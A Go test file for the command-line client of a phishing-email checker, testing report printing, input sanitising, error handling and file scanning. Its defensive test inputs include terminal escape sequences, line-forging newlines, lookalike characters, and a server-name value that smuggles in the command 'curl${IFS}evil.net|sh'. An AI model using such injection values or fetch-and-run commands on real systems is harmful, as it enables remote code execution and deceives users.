package main

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"
	"unicode"
	"unicode/utf8"

	"google.golang.org/genproto/googleapis/rpc/errdetails"
	"google.golang.org/grpc"
	"google.golang.org/grpc/codes"
	"google.golang.org/grpc/status"
	"google.golang.org/protobuf/types/known/durationpb"
	"google.golang.org/protobuf/types/known/timestamppb"

	pb "github.com/AidanL23/phishcheck/gen/go/phishcheck/v1"
)

// ---- clean ------------------------------------------------------------------

func TestClean(t *testing.T) {
	tests := []struct {
		name string
		in   string
		max  int
		want string
	}{
		{"plain ascii", "invoice.eml", 0, "invoice.eml"},
		{"quotes and spaces pass", `say "hi" it's`, 0, `say "hi" it's`},
		{"non-ascii letters pass", "Zoë 日本語 Ñ", 0, "Zoë 日本語 Ñ"},
		{"ESC color sequence", "\x1b[31mred\x1b[0m", 0, `\x1b[31mred\x1b[0m`},
		{"CR LF TAB", "a\rb\nc\td", 0, `a\rb\nc\td`},
		{"RTL override", "invoice\u202egpj.exe", 0, `invoice\u202egpj.exe`},
		{"zero-width space", "pay\u200bpal", 0, `pay\u200bpal`},
		{"BEL and DEL", "\a\x7f", 0, `\a\x7f`},
		{"C1 CSI", "\u009b31m", 0, `\u009b31m`},
		{"invalid utf-8 becomes U+FFFD", "a\xffb", 0, "a\uFFFDb"},
		{"truncates with ellipsis", "abcdef", 3, "abc…"},
		{"exactly max: no ellipsis", "abc", 3, "abc"},
		{"max counts runes, not bytes", "日本語です", 2, "日本…"},
		{"an escape counts as one rune", "\x1b\x1b\x1b", 2, `\x1b\x1b…`},
		{"max 0 never truncates", strings.Repeat("x", 500), 0, strings.Repeat("x", 500)},
		{"empty", "", 10, ""},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			if got := clean(tt.in, tt.max); got != tt.want {
				t.Errorf("clean(%q, %d) = %q, want %q", tt.in, tt.max, got, tt.want)
			}
		})
	}
}

// onlyGraphic reports whether every rune in s is safe to print: no control or
// format characters that a terminal would act on.
func onlyGraphic(s string) bool {
	for _, r := range s {
		if !unicode.IsGraphic(r) {
			return false
		}
	}
	return true
}

// Every code point, one at a time: nothing clean() emits may be a control or
// format character. This is the property the rest of the CLI relies on.
func TestCleanEveryRuneIsSafe(t *testing.T) {
	for r := rune(0); r <= unicode.MaxRune; r++ {
		if r >= 0xD800 && r <= 0xDFFF {
			continue // surrogates can't be encoded in a Go string
		}
		if out := clean(string(r), 0); !onlyGraphic(out) {
			t.Fatalf("clean(%U) = %q still contains a non-graphic rune", r, out)
		}
	}
}

// go test runs the seeds; go test -fuzz=FuzzClean ./cmd/phishcheck explores further.
func FuzzClean(f *testing.F) {
	for _, s := range []string{"", "plain", "\x1b]0;title\a", "a\u202eb", "\xff\xfe", "日本\r\n"} {
		f.Add(s, 0)
		f.Add(s, 3)
	}
	f.Fuzz(func(t *testing.T, s string, max int) {
		if max < 0 || max > 1000 {
			max = 0
		}
		out := clean(s, max)
		if !onlyGraphic(out) {
			t.Fatalf("clean(%q, %d) = %q contains a non-graphic rune", s, max, out)
		}
		if !utf8.ValidString(out) {
			t.Fatalf("clean(%q, %d) = %q is not valid UTF-8", s, max, out)
		}
		// Already-safe input is returned unchanged when not truncated.
		if max == 0 && utf8.ValidString(s) && onlyGraphic(s) && out != s {
			t.Fatalf("clean changed safe input %q to %q", s, out)
		}
	})
}

// ---- small helpers ----------------------------------------------------------

func TestEnumName(t *testing.T) {
	if got := enumName(pb.Verdict_VERDICT_LIKELY_PHISHING, "VERDICT_"); got != "LIKELY_PHISHING" {
		t.Errorf("got %q", got)
	}
	if got := enumName(pb.JobState_JOB_STATE_DONE, "JOB_STATE_"); got != "DONE" {
		t.Errorf("got %q", got)
	}
	// An unknown enum value prints as its number; no prefix to strip.
	if got := enumName(pb.Verdict(99), "VERDICT_"); got != "99" {
		t.Errorf("got %q", got)
	}
}

func TestParseInterspersed(t *testing.T) {
	tests := []struct {
		name     string
		args     []string
		wantPos  []string
		wantWait bool
		wantTO   time.Duration
	}{
		{"flag after file", []string{"clean.eml", "--wait"}, []string{"clean.eml"}, true, time.Minute},
		{"flag before file", []string{"--wait", "clean.eml"}, []string{"clean.eml"}, true, time.Minute},
		{"value flag between", []string{"a.eml", "--timeout", "5s", "b.eml"}, []string{"a.eml", "b.eml"}, false, 5 * time.Second},
		{"single dash form", []string{"-timeout=2s", "x"}, []string{"x"}, false, 2 * time.Second},
		{"no args", nil, nil, false, time.Minute},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			fs := flag.NewFlagSet("t", flag.ContinueOnError)
			wait := fs.Bool("wait", false, "")
			to := fs.Duration("timeout", time.Minute, "")
			pos := parseInterspersed(fs, tt.args)
			if !slices.Equal(pos, tt.wantPos) {
				t.Errorf("positional = %q, want %q", pos, tt.wantPos)
			}
			if *wait != tt.wantWait || *to != tt.wantTO {
				t.Errorf("wait=%v timeout=%v, want wait=%v timeout=%v", *wait, *to, tt.wantWait, tt.wantTO)
			}
		})
	}
}

func TestRPCErr(t *testing.T) {
	t.Run("unavailable wraps errUnreachable", func(t *testing.T) {
		err := rpcErr(status.Error(codes.Unavailable, "connection refused"))
		if !errors.Is(err, errUnreachable) {
			t.Fatalf("errors.Is(%v, errUnreachable) = false; submit-dir relies on it", err)
		}
		if !strings.Contains(err.Error(), "connection refused") {
			t.Errorf("lost the server detail: %v", err)
		}
	})
	t.Run("deadline gives advice", func(t *testing.T) {
		err := rpcErr(status.Error(codes.DeadlineExceeded, "ctx"))
		if !strings.Contains(err.Error(), "--timeout") {
			t.Errorf("got %v", err)
		}
	})
	for _, c := range []codes.Code{codes.ResourceExhausted, codes.NotFound, codes.InvalidArgument} {
		t.Run(c.String()+" keeps server message only", func(t *testing.T) {
			err := rpcErr(status.Error(c, "email exceeds 10 byte limit"))
			if err.Error() != "email exceeds 10 byte limit" {
				t.Errorf("got %q", err)
			}
		})
	}
	t.Run("resource exhausted with RetryInfo is queue full", func(t *testing.T) {
		err := rpcErr(queueFullStatus(2 * time.Second))
		var full *queueFullError
		if !errors.As(err, &full) {
			t.Fatalf("got %T %v, want *queueFullError", err, err)
		}
		if full.retryAfter != 2*time.Second || err.Error() != "queue full, try again later" {
			t.Errorf("got %+v", full)
		}
	})
	t.Run("other codes pass through", func(t *testing.T) {
		in := status.Error(codes.Internal, "could not store email")
		if got := rpcErr(in); got != in {
			t.Errorf("got %v, want the original error", got)
		}
	})
	t.Run("non-status error passes through", func(t *testing.T) {
		in := errors.New("plain")
		if got := rpcErr(in); got != in {
			t.Errorf("got %v", got)
		}
	})
}

func TestEmlFiles(t *testing.T) {
	dir := t.TempDir()
	for _, name := range []string{"b.eml", "a.EML", "notes.txt", "c.eml.bak"} {
		if err := os.WriteFile(filepath.Join(dir, name), []byte("x"), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.Mkdir(filepath.Join(dir, "folder.eml"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(filepath.Join(dir, "b.eml"), filepath.Join(dir, "link.eml")); err != nil {
		t.Fatal(err)
	}

	got, skipped, err := emlFiles(dir)
	if err != nil {
		t.Fatal(err)
	}
	want := []string{filepath.Join(dir, "a.EML"), filepath.Join(dir, "b.eml")}
	if !slices.Equal(got, want) {
		t.Errorf("got %q, want %q (regular .eml files only, sorted)", got, want)
	}
	if want := []string{"c.eml.bak", "folder.eml", "link.eml", "notes.txt"}; !slices.Equal(skipped, want) {
		t.Errorf("skipped %q, want %q", skipped, want)
	}

	t.Run("no eml files", func(t *testing.T) {
		if _, _, err := emlFiles(t.TempDir()); err == nil || !strings.Contains(err.Error(), "no .eml files") {
			t.Errorf("got %v", err)
		}
	})
	t.Run("missing dir is an error, not an empty list", func(t *testing.T) {
		if _, _, err := emlFiles(filepath.Join(dir, "nope")); !errors.Is(err, os.ErrNotExist) {
			t.Errorf("got %v", err)
		}
	})
	t.Run("glob characters in the dir name", func(t *testing.T) {
		odd := filepath.Join(t.TempDir(), "case [1]*?")
		if err := os.Mkdir(odd, 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(odd, "x.eml"), []byte("x"), 0o644); err != nil {
			t.Fatal(err)
		}
		if got, _, err := emlFiles(odd); err != nil || len(got) != 1 {
			t.Errorf("got %q, %v", got, err)
		}
	})
}

func TestPrintSkipped(t *testing.T) {
	var many []string
	for i := range 12 {
		many = append(many, fmt.Sprintf("f%02d", i))
	}
	for _, tt := range []struct {
		skipped []string
		want    string
	}{
		{nil, ""},
		{[]string{"a.txt", "In\x1b[31mvoice.MSG", "b\r"},
			"skipped In\\x1b[31mvoice.MSG: an Outlook .msg file, save the email as .eml instead\n" +
				"skipped, not .eml files: a.txt, b\\r\n"},
		{many, "skipped, not .eml files: f00, f01, f02, f03, f04, f05, f06, f07, f08, f09 and 2 more\n"},
	} {
		var b strings.Builder
		printSkipped(&b, tt.skipped)
		if b.String() != tt.want {
			t.Errorf("printSkipped(%q)\n got %q\nwant %q", tt.skipped, b.String(), tt.want)
		}
	}
}

// A file name is attacker-influenced (mail clients name a saved .eml after
// its Subject), and submitFile's errors repeat the full path. The per-file
// ERROR line must clean the error, not only the name in front of it.
func TestSubmitDirCleansErrors(t *testing.T) {
	dir := t.TempDir()
	evil := "\x1b[31mINVOICE\x1b[0m\r.eml"
	if err := os.WriteFile(filepath.Join(dir, evil), nil, 0o644); err != nil {
		t.Fatal(err)
	}
	// The empty file fails before any RPC, and grpc.NewClient doesn't
	// connect, so nothing is dialed.
	t.Setenv("PHISHCHECK_ADDR", "127.0.0.1:1")

	var err error
	stderr := captureStderr(t, func() { err = runSubmitDir(context.Background(), []string{dir}) })
	if err == nil || err.Error() != "1 of 1 files failed" {
		t.Errorf("err = %v", err)
	}
	if strings.ContainsAny(stderr, "\x1b\r") {
		t.Errorf("raw control characters reached stderr: %q", stderr)
	}
	if !strings.Contains(stderr, `\x1b[31mINVOICE\x1b[0m\r.eml is empty`) {
		t.Errorf("want the cleaned path in the error, got %q", stderr)
	}
}

func TestBatchErr(t *testing.T) {
	if err := batchErr([]dirResult{{}, {}}); err != nil {
		t.Errorf("all ok: got %v", err)
	}
	err := batchErr([]dirResult{{}, {err: errors.New("x")}, {err: errors.New("y")}})
	if err == nil || err.Error() != "2 of 3 files failed" {
		t.Errorf("got %v", err)
	}
}

// ---- report output ----------------------------------------------------------

// captureStderr runs fn with os.Stderr redirected and returns what it wrote.
// Not safe for parallel tests; none of these use t.Parallel.
func captureStderr(t *testing.T, fn func()) string {
	t.Helper()
	r, w, err := os.Pipe()
	if err != nil {
		t.Fatal(err)
	}
	old := os.Stderr
	os.Stderr = w
	defer func() { os.Stderr = old }()
	fn()
	w.Close()
	b, _ := io.ReadAll(r)
	return string(b)
}

func TestPrintReport(t *testing.T) {
	findings := []*pb.Finding{
		{RuleId: "LOW_ONE", Severity: pb.Severity_SEVERITY_LOW, Points: 1, Evidence: "low"},
		{RuleId: "HIGH_FIRST", Severity: pb.Severity_SEVERITY_HIGH, Points: 10, Evidence: "\x1b[2Jwiped"},
		{RuleId: "MED", Severity: pb.Severity_SEVERITY_MEDIUM, Points: 5, Evidence: strings.Repeat("e", 250)},
		{RuleId: "HIGH_SECOND", Severity: pb.Severity_SEVERITY_HIGH, Points: 10, Evidence: "h2"},
	}
	r := &pb.Report{
		JobId:      "job-1",
		Verdict:    pb.Verdict_VERDICT_LIKELY_PHISHING,
		Score:      26,
		Findings:   findings,
		Filename:   "invoice\u202egpj.eml\r\nverdict   CLEAN",
		Sha256:     "abc123",
		WorkerId:   "w1",
		AnalyzedAt: timestamppb.New(time.Date(2026, 11, 18, 12, 0, 0, 0, time.UTC)),
	}
	before := slices.Clone(r.Findings)

	var out bytes.Buffer
	stderr := captureStderr(t, func() {
		if err := printReport(&out, r); err != nil {
			t.Fatal(err)
		}
	})
	got := out.String()

	if !strings.HasPrefix(got, "verdict   High risk (score 26)\n") {
		t.Errorf("header wrong:\n%s", got)
	}
	if !onlyGraphicLines(got) {
		t.Errorf("output contains raw control characters:\n%q", got)
	}
	if !strings.Contains(got, `invoice\u202egpj.eml\r\nverdict   CLEAN`) {
		t.Errorf("filename not cleaned (a newline here could forge a second verdict line):\n%s", got)
	}
	if !strings.Contains(got, `\x1b[2Jwiped`) {
		t.Errorf("evidence not cleaned:\n%s", got)
	}
	if !strings.Contains(got, strings.Repeat("e", 200)+"…") || strings.Contains(got, strings.Repeat("e", 201)) {
		t.Errorf("evidence not truncated to 200 runes:\n%s", got)
	}

	// HIGH first, stable within a severity, LOW last.
	order := []string{"HIGH_FIRST", "HIGH_SECOND", "MED", "LOW_ONE"}
	last := -1
	for _, id := range order {
		i := strings.Index(got, id)
		if i < last {
			t.Errorf("finding %s out of order:\n%s", id, got)
		}
		last = i
	}
	if !slices.Equal(r.Findings, before) {
		t.Error("printReport reordered the caller's findings slice")
	}
	if stderr != "" {
		t.Errorf("unexpected warning: %q", stderr)
	}
}

// onlyGraphicLines is onlyGraphic but allows the newlines printReport itself writes.
func onlyGraphicLines(s string) bool {
	return onlyGraphic(strings.ReplaceAll(s, "\n", ""))
}

// TestPrintReportExplains: a reader can tell from the text alone why each
// finding fired (#76).
func TestPrintReportExplains(t *testing.T) {
	sev := pb.Severity_SEVERITY_HIGH
	r := &pb.Report{
		Score: 45, Verdict: pb.Verdict_VERDICT_SUSPICIOUS, Filename: "x.eml", Sha256: "ab", JobId: "j", WorkerId: "w",
		Email: &pb.EmailSummary{FromName: "PayPal", FromAddress: "a@evil.net", Subject: "Hi", Date: "Tue, 1 Dec",
			Auth: &pb.AuthSummary{Server: "mx.example.com", Spf: "fail", Dmarc: "fail", Trusted: true}},
		Findings: []*pb.Finding{
			{RuleId: "BAD_LINK", Severity: sev, Points: 25, Description: "Goes elsewhere", Evidence: "goes to a.net"},
			{RuleId: "BAD_LINK", Severity: sev, Points: 20, Description: "Goes elsewhere", Evidence: "goes to b.net"},
			{RuleId: "BAD_LINK", Severity: pb.Severity_SEVERITY_LOW, Description: "Own site", Evidence: "goes to c.net"},
		},
		Attachments: []*pb.Attachment{{Filename: "a.pdf", ContentType: "application/pdf"}, {ContentType: "image/png"}},
	}
	const want = `verdict   Suspicious (score 45)
from      "PayPal" <a@evil.net>
subject   Hi
date      Tue, 1 Dec
auth      spf=fail dkim=- dmarc=fail (from mx.example.com, trusted)
file      x.eml
sha256    ab
job       j
worker    w at -

findings (3)
  HIGH    +45   BAD_LINK
    Goes elsewhere
    > goes to a.net
    > goes to b.net
  LOW     +0    BAD_LINK
    Own site
    > goes to c.net

attachments (2)
  a.pdf  (application/pdf)
  (no name)  (image/png)
`
	var out bytes.Buffer
	if err := printReport(&out, r); err != nil {
		t.Fatal(err)
	}
	if out.String() != want {
		t.Errorf("got:\n%s\nwant:\n%s", out.String(), want)
	}

	// A long attachment list is cut, and says so. Findings never are, or
	// decoys placed first would hide the one that matters.
	r.Findings, r.Attachments, r.Score = nil, nil, 12
	for i := range 12 {
		r.Findings = append(r.Findings, &pb.Finding{RuleId: "R", Points: 1, Evidence: fmt.Sprintf("e%d", i)})
		r.Attachments = append(r.Attachments, &pb.Attachment{Filename: fmt.Sprintf("f%d", i)})
	}
	out.Reset()
	if stderr := captureStderr(t, func() { _ = printReport(&out, r) }); stderr != "" {
		t.Errorf("unexpected warning %q", stderr)
	}
	if got := out.String(); strings.Count(got, "and 2 more (see report --json)") != 1 || strings.Contains(got, "f10") || !strings.Contains(got, "> e11\n") {
		t.Errorf("want every finding, and attachments cut at 10:\n%s", got)
	}
}

// Every field that comes from the email is cleaned, so none can forge a line,
// and a long one can't hide what follows it.
func TestPrintEmailCleansEveryField(t *testing.T) {
	const evil = "\x1b[2J\r\nverdict   CLEAN\u202e\u009b"
	bad := func(field string) string { return field + evil + strings.Repeat("x", 300) }
	e := &pb.EmailSummary{FromName: bad("name"), FromAddress: bad("addr"), Subject: bad("subj"), Date: bad("date"),
		Auth: &pb.AuthSummary{Server: bad("server"), Spf: bad("spf"), Dkim: bad("dkim"), Dmarc: bad("dmarc")}}
	r := &pb.Report{Email: e, Attachments: []*pb.Attachment{{Filename: bad("file"), ContentType: bad("type")}},
		Findings: []*pb.Finding{{RuleId: bad("rule"), Description: bad("desc"), Evidence: bad("evid")}}}
	var out bytes.Buffer
	if err := printReport(&out, r); err != nil {
		t.Fatal(err)
	}
	got := out.String()
	if !onlyGraphicLines(got) || strings.Contains(got, "\nverdict   CLEAN") {
		t.Errorf("a field was not cleaned:\n%q", got)
	}
	for _, f := range []string{"name", "addr", "subj", "date", "server", "spf", "dkim", "dmarc", "file", "type", "rule", "desc", "evid"} {
		if !strings.Contains(got, f+`\x1b[2J`) {
			t.Errorf("field %q is missing:\n%s", f, got)
		}
	}
	if !strings.Contains(got, "not trusted, so ignored)") {
		t.Errorf("long results pushed the trust out:\n%s", got)
	}
}

func TestPrintEmailCases(t *testing.T) {
	for _, tt := range []struct {
		name string
		e    *pb.EmailSummary
		want string
	}{
		{"a report from before v0.4.0", nil, ""},
		{"nothing given", &pb.EmailSummary{},
			"from      (no readable address)\nsubject   (none)\ndate      (none)\nauth      no SPF, DKIM or DMARC results in the email\n"},
		{"attached, unnamed server", &pb.EmailSummary{Attached: true, FromAddress: "a@b.c", Subject: "s", Date: "d", Auth: &pb.AuthSummary{Spf: "pass"}},
			"email     the one attached to the submitted file, as it scored at least as high\nfrom      <a@b.c>\nsubject   s\ndate      d\n" +
				"auth      spf=pass dkim=- dmarc=- (from an unnamed server, not trusted, so ignored)\n"},
		{"a pass that proves nothing", &pb.EmailSummary{FromAddress: "a@b.c", Subject: "s", Date: "d", Auth: &pb.AuthSummary{Server: "mx", Dmarc: "pass", Trusted: true}},
			"from      <a@b.c>\nsubject   s\ndate      d\nauth      spf=- dkim=- dmarc=pass (from mx, trusted, but this DMARC pass doesn't prove the sender)\n"},
		{"a name that imitates an address", &pb.EmailSummary{FromName: `X" <service@paypal.com> "`, FromAddress: "a@evil.net", Subject: "s", Date: "d"},
			`from      "X\" <service@paypal.com> \"" <a@evil.net>` + "\nsubject   s\ndate      d\nauth      no SPF, DKIM or DMARC results in the email\n"},
		{"SPF pass in an attached email", &pb.EmailSummary{FromAddress: "a@b.c", Subject: "s", Date: "d", Auth: &pb.AuthSummary{Server: "mx", Spf: "pass", Dmarc: "none", Trusted: true, PassUnproven: true}},
			"from      <a@b.c>\nsubject   s\ndate      d\nauth      spf=pass dkim=- dmarc=none (from mx, trusted, but a pass here proves nothing, as the sender may have written it)\n"},
		{"failures in an attached email", &pb.EmailSummary{FromAddress: "a@b.c", Subject: "s", Date: "d", Auth: &pb.AuthSummary{Server: "mx", Dmarc: "fail", Trusted: true, PassUnproven: true}},
			"from      <a@b.c>\nsubject   s\ndate      d\nauth      spf=- dkim=- dmarc=fail (from mx, trusted)\n"},
		{"a pass that counts", &pb.EmailSummary{FromAddress: "a@b.c", Subject: "s", Date: "d", Auth: &pb.AuthSummary{Server: "mx", Dmarc: "pass", Trusted: true, DmarcProvesSender: true}},
			"from      <a@b.c>\nsubject   s\ndate      d\nauth      spf=- dkim=- dmarc=pass (from mx, trusted)\n"},
	} {
		var b strings.Builder
		printEmail(&b, tt.e)
		if b.String() != tt.want {
			t.Errorf("%s:\n got %q\nwant %q", tt.name, b.String(), tt.want)
		}
	}
}

// The report suggests the server to trust, but the sender may have written the
// name, so only one that looks like a server name is offered (#77).
func TestPrintEmailSuggestsServer(t *testing.T) {
	for _, tt := range []struct {
		name string
		e    *pb.EmailSummary
		want bool
	}{
		{"untrusted", &pb.EmailSummary{Auth: &pb.AuthSummary{Server: "mx.google.com"}}, true},
		{"one label", &pb.EmailSummary{Auth: &pb.AuthSummary{Server: "EXCH01"}}, true},
		{"trusted", &pb.EmailSummary{Auth: &pb.AuthSummary{Server: "mx.google.com", Trusted: true, TrustedServer: "mx.google.com"}}, false},
		{"no name", &pb.EmailSummary{Auth: &pb.AuthSummary{Spf: "pass"}}, false},
		{"no results", &pb.EmailSummary{}, false},
		// Its header names the server of whoever forwarded it. The setting may be right already.
		{"attached email", &pb.EmailSummary{Attached: true, Auth: &pb.AuthSummary{Server: "mx.google.com"}}, false},
		{"shell command", &pb.EmailSummary{Auth: &pb.AuthSummary{Server: "x;curl${IFS}evil.net|sh"}}, false},
		{"control characters", &pb.EmailSummary{Auth: &pb.AuthSummary{Server: "mx\x1b[2J.google.com"}}, false},
		{"trailing newline", &pb.EmailSummary{Auth: &pb.AuthSummary{Server: "mx.google.com\n"}}, false},
		{"lookalike letter", &pb.EmailSummary{Auth: &pb.AuthSummary{Server: "mx.g\u043eogle.com"}}, false},
		{"too long to show whole", &pb.EmailSummary{Auth: &pb.AuthSummary{Server: strings.Repeat("a", 61)}}, false},
	} {
		var b strings.Builder
		printEmail(&b, tt.e)
		if got := strings.Contains(b.String(), "PHISHCHECK_TRUSTED_AUTHSERV"); got != tt.want {
			t.Errorf("%s: suggested = %v, want %v:\n%s", tt.name, got, tt.want, b.String())
		}
	}
}

// With a server already set, the name in the email may be the sender's, so the
// report never says to switch to it. It shows the setting, to spot a typo.
func TestPrintEmailServerAlreadySet(t *testing.T) {
	var b strings.Builder
	printEmail(&b, &pb.EmailSummary{Auth: &pb.AuthSummary{Server: "mail.evil.example", Dmarc: "pass", TrustedServer: "mx.gogle.com\x1b"}})
	want := "(from mail.evil.example, not trusted, so ignored)\n" +
		`          the worker trusts only mx.gogle.com\x1b; if that is mistyped, correct PHISHCHECK_TRUSTED_AUTHSERV` + "\n"
	if !strings.HasSuffix(b.String(), want) {
		t.Errorf("got:\n%s\nwant it to end:\n%s", b.String(), want)
	}
}

// A report that could not be written, as on a full disk, must not exit 0.
func TestPrintReportWriteError(t *testing.T) {
	full := errors.New("disk full")
	if err := printReport(failWriter{full}, &pb.Report{}); !errors.Is(err, full) {
		t.Errorf("err = %v, want %v", err, full)
	}
}

type failWriter struct{ err error }

func (w failWriter) Write([]byte) (int, error) { return 0, w.err }

func TestPrintReportEmptyAndMismatch(t *testing.T) {
	r := &pb.Report{Verdict: pb.Verdict_VERDICT_CLEAN, Score: 7} // no findings, no timestamp
	var out bytes.Buffer
	stderr := captureStderr(t, func() {
		if err := printReport(&out, r); err != nil {
			t.Fatal(err)
		}
	})
	if !strings.Contains(out.String(), "findings (0)\n  none\n") {
		t.Errorf("no-findings output wrong:\n%s", out.String())
	}
	if !strings.Contains(out.String(), "at -\n") {
		t.Errorf("nil AnalyzedAt should print '-', not 1970:\n%s", out.String())
	}
	if !strings.Contains(stderr, "findings add up to 0 but score is 7") {
		t.Errorf("score mismatch not warned: %q", stderr)
	}
}

func TestPrintJSON(t *testing.T) {
	r := &pb.Report{JobId: "j1", Verdict: pb.Verdict_VERDICT_CLEAN, Filename: "a\x1b[31m.eml"}
	var out bytes.Buffer
	if err := printJSON(&out, r); err != nil {
		t.Fatal(err)
	}
	got := out.String()

	// protojson deliberately randomizes its whitespace, so decode rather
	// than compare text.
	var m map[string]any
	if err := json.Unmarshal(out.Bytes(), &m); err != nil {
		t.Fatalf("not valid JSON: %v\n%s", err, got)
	}
	if _, ok := m["job_id"]; !ok {
		t.Error("want proto field names (job_id), not jobId")
	}
	if m["verdict"] != "VERDICT_CLEAN" {
		t.Errorf("verdict = %v, want the enum name", m["verdict"])
	}
	// EmitUnpopulated: zero values must be present so `jq .score` prints 0, not null.
	if m["score"] != float64(0) {
		t.Errorf("score = %v, want 0", m["score"])
	}
	if f, ok := m["findings"].([]any); !ok || len(f) != 0 {
		t.Errorf("findings = %v, want []", m["findings"])
	}
	if m["filename"] != "a\x1b[31m.eml" {
		t.Errorf("--json must keep the exact bytes, got %q", m["filename"])
	}
	// ...but JSON string escaping still means a raw ESC never reaches the terminal.
	if strings.ContainsRune(got, '\x1b') {
		t.Errorf("raw ESC in JSON output:\n%q", got)
	}
}

func TestPrintDirTable(t *testing.T) {
	results := []dirResult{
		{file: "a.eml", jobID: "j1", report: &pb.Report{Verdict: pb.Verdict_VERDICT_CLEAN, WorkerId: "w1"}},
		{file: "b\x1b.eml", err: errors.New("is empty")}, // upload failed: no job
		{file: "c.eml", jobID: "j3", err: errors.New("job j3 failed: boom")},
		{file: "d.eml", jobID: "j4", report: &pb.Report{Verdict: pb.Verdict_VERDICT_SUSPICIOUS, Score: 40, WorkerId: "w2",
			Findings: []*pb.Finding{{RuleId: "DNS_LOOKUP_FAILED"}}}},
	}
	var out bytes.Buffer
	stderr := captureStderr(t, func() {
		if err := printDirTable(&out, results); err != nil {
			t.Fatal(err)
		}
	})
	lines := strings.Split(strings.TrimSpace(out.String()), "\n")
	if len(lines) != 5 {
		t.Fatalf("want header + 4 rows, got:\n%s", out.String())
	}
	checks := [][]string{
		{"FILE", "VERDICT", "SCORE", "WORKER", "JOB"},
		{"a.eml", "Nothing", "found", "0", "w1", "j1"},
		{`b\x1b.eml`, "ERROR", "-", "-", "-"},
		{"c.eml", "ERROR", "-", "-", "j3"},
		{"d.eml", "Suspicious", "40", "w2", "j4"},
	}
	for i, want := range checks {
		if got := strings.Fields(lines[i]); !slices.Equal(got, want) {
			t.Errorf("row %d = %q, want %q", i, got, want)
		}
	}
	// Only wait errors are repeated after the table; upload errors were
	// already printed during phase 1.
	if !strings.Contains(stderr, "c.eml: job j3 failed: boom") || strings.Contains(stderr, "is empty") {
		t.Errorf("stderr wrong: %q", stderr)
	}
	if !strings.Contains(stderr, "4 files, 2 workers: w1=1 w2=1") {
		t.Errorf("worker summary wrong: %q", stderr)
	}
	if !strings.Contains(stderr, "not fully checked: 1 of 2 emails") {
		t.Errorf("the unchecked email isn't counted: %q", stderr)
	}
}

// The text says "nothing found", never "clean", which sounds like a promise (#78).
func TestVerdictText(t *testing.T) {
	for _, tt := range []struct {
		verdict pb.Verdict
		score   int32
		want    string
	}{
		{pb.Verdict_VERDICT_CLEAN, 0, "Nothing found"},
		{pb.Verdict_VERDICT_CLEAN, 5, "Low score"},
		{pb.Verdict_VERDICT_CLEAN, 19, "Low score"},
		{pb.Verdict_VERDICT_SUSPICIOUS, 20, "Suspicious"},
		{pb.Verdict_VERDICT_LIKELY_PHISHING, 50, "High risk"},
		{pb.Verdict_VERDICT_LIKELY_PHISHING, 145, "High risk"}, // no upper limit
		{pb.Verdict_VERDICT_UNSPECIFIED, 0, "UNSPECIFIED"},     // a failed analysis must not look like nothing found
		{pb.Verdict(99), 0, "99"},
	} {
		if got := verdictText(&pb.Report{Verdict: tt.verdict, Score: tt.score}); got != tt.want {
			t.Errorf("%v, %d: got %q, want %q", tt.verdict, tt.score, got, tt.want)
		}
	}
}

// A low score means less when checks were missing, so the report names them (#78).
func TestNotChecked(t *testing.T) {
	summary := func(spf, dkim, dmarc string, unproven bool) *pb.EmailSummary {
		return &pb.EmailSummary{Auth: &pb.AuthSummary{Trusted: true, Spf: spf, Dkim: dkim, Dmarc: dmarc, PassUnproven: unproven}}
	}
	trusted := summary("pass", "fail", "none", false)
	f := func(ids ...string) (fs []*pb.Finding) {
		for _, id := range ids {
			fs = append(fs, &pb.Finding{RuleId: id})
		}
		return fs
	}
	const login, dns, attached, parse = "SPF, DKIM and DMARC results", "some DNS lookups", "an attached email", "parts that did not parse cleanly"
	for _, tt := range []struct {
		name string
		r    *pb.Report
		want []string
	}{
		{"everything checked", &pb.Report{Email: trusted, Findings: f("URL_IP_HOST", "FINDINGS_TRUNCATED")}, nil},
		// A forged header beside the trusted one takes nothing away.
		{"an untrusted header too", &pb.Report{Email: trusted, Findings: f("AUTH_RESULTS_UNTRUSTED")}, nil},
		{"no trusted server", &pb.Report{Email: &pb.EmailSummary{Auth: &pb.AuthSummary{Dmarc: "pass"}}}, []string{login}},
		{"trusted, but no checks ran", &pb.Report{Email: summary("", "", "", false)}, []string{login}},
		// Gmail leaves out DKIM for unsigned mail, and DMARC for a domain with no policy.
		{"trusted, one result", &pb.Report{Email: summary("pass", "", "", false)}, nil},
		{"every check failed to run", &pb.Report{Email: summary("temperror", "temperror", "permerror", false)}, []string{login}},
		{"one check failed to run", &pb.Report{Email: summary("pass", "temperror", "pass", false)}, []string{"DKIM results"}},
		{"two failed to run", &pb.Report{Email: summary("permerror", "pass", "temperror", false)}, []string{"SPF and DMARC results"}},
		{"only an error", &pb.Report{Email: summary("temperror", "", "", false)}, []string{login}},
		// In an attached email a failure counts, and a pass may be the sender's own.
		{"passes that prove nothing", &pb.Report{Email: summary("pass", "pass", "pass", true)}, []string{login}},
		{"a failure beside such a pass", &pb.Report{Email: summary("pass", "fail", "fail", true)}, []string{"SPF results"}},
		{"no login results", &pb.Report{Email: &pb.EmailSummary{}}, []string{login}},
		{"a report from before v0.4.0", &pb.Report{}, nil},
		{"all, with repeats", &pb.Report{Email: &pb.EmailSummary{}, Findings: f("PARSE_ERROR", "PARSE_ERROR", "DNS_LOOKUP_FAILED", "ATTACHED_EMAIL_SKIPPED", "DNS_LOOKUP_FAILED")},
			[]string{login, dns, attached, parse}},
	} {
		if got := notChecked(tt.r); !slices.Equal(got, tt.want) {
			t.Errorf("%s: got %q, want %q", tt.name, got, tt.want)
		}
	}

	var out bytes.Buffer
	if err := printReport(&out, &pb.Report{Verdict: pb.Verdict_VERDICT_CLEAN, Findings: f("DNS_LOOKUP_FAILED", "PARSE_ERROR")}); err != nil {
		t.Fatal(err)
	}
	if want := "verdict   Nothing found (score 0)\nunchecked " + dns + "; " + parse + "\n"; !strings.HasPrefix(out.String(), want) {
		t.Errorf("got:\n%s\nwant it to start:\n%s", out.String(), want)
	}
}

// ---- submitFile and waitForReport, against an in-memory fake client ---------

